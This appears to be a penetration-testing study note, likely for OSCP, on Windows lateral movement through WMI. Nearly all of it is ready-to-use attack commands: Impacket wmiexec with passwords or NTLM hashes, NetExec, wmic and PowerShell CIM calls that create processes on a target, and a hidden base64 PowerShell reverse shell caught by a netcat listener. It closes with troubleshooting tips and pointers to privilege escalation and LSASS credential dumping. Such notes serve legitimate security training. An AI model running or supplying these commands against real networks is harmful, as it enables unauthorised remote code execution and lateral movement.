# WMI

## When

Port **135** is open and you have credentials for a user who is **local admin** on the target. WMI is the fallback when WinRM is closed and you want no service and no binary on disk.

## Goal

Create a process on the remote host through WMI and get a shell.

## How it works

WMI (Windows Management Instrumentation) is the management interface of Windows. The client connects over RPC (port 135, then a dynamic port) and calls methods on classes such as `Win32_Process`.

```text
135/tcp + dynamic high port
Needs local admin on the target
Needs the WMI service running (default)
```

> `Win32_Process.Create` starts a process on the remote host. The process runs as the authenticated user, not as SYSTEM.

## Attacks

### 1. Impacket (from Kali)

```shell
impacket-wmiexec <domain>/<user>:'<pass>'@<ip>
impacket-wmiexec -hashes :<ntlm> <domain>/<user>@<ip>
```

> Semi-interactive shell: each command runs in a new process, output is written to a temp file and read back. No service, no binary on disk.

```shell
impacket-wmiexec <domain>/<user>:'<pass>'@<ip> "whoami"
```

> Single command, no shell.

### 2. NetExec

```shell
nxc wmi <ip> -u <user> -p '<pass>' -x "whoami"
nxc wmi <ip> -u <user> -H <ntlm> -X "whoami"
```

> `-x` runs cmd, `-X` runs PowerShell.

### 3. wmic (from a Windows host)

```cmd
wmic /node:<target> /user:<domain>\<user> /password:<pass> process call create "cmd.exe /c whoami > C:\Windows\Temp\out.txt"
```

> One process, no output returned: redirect it to a file and read it over SMB. `wmic` is deprecated but still present on most targets.

### 4. PowerShell / CIM (from a Windows host)

```powershell
$username = '<domain>\<user>'
$password = '<pass>'
$secureString = ConvertTo-SecureString $password -AsPlaintext -Force
$credential = New-Object System.Management.Automation.PSCredential $username, $secureString

$session = New-CimSession -ComputerName <target> -Credential $credential
Invoke-CimMethod -CimSession $session -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = 'cmd.exe /c whoami > C:\Windows\Temp\out.txt'}
```

> `New-CimSession` uses WSMan by default. If it fails, force DCOM:

```powershell
$options = New-CimSessionOption -Protocol Dcom
$session = New-CimSession -ComputerName <target> -Credential $credential -SessionOption $options
```

### 5. Reverse shell

```powershell
$payload = 'powershell -nop -w hidden -e <base64>'
Invoke-CimMethod -CimSession $session -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = $payload}
```

```shell
nc -lvnp <port>
```

> The base64 must be UTF-16LE. Generate it with [[OSCP/TTP/🧩 Pre-exploitation/Shells/Windows/Windows Shells|Windows Shells]] or `msfvenom -f powershell`.

## Common mistakes

```text
Access denied with valid creds   → user is not local admin on the target
135 filtered                     → WMI blocked; use WinRM or SMB
No output from wmic              → normal: redirect to a file and read it
New-CimSession fails             → force -Protocol Dcom
Process runs but no shell        → payload not UTF-16LE, or listener on the wrong port
```

## Next

| Finding | Go to |
| --- | --- |
| Command executed | reverse shell, then privesc |
| WMI blocked | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/WinRM\|WinRM]] or [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/DCOM\|DCOM]] |
| Need a full shell | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Tools/PsExec\|PsExec]] |
| Need a hash | [[OSCP/TTP/🗄️ Active Directory/Credential Access/LSASS\|LSASS]] |

## Related

- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/WinRM|WinRM]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/DCOM|DCOM]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Tools/PsExec|PsExec]]
- [[OSCP/TTP/🗄️ Active Directory/Playbook|Assumed Breach]]
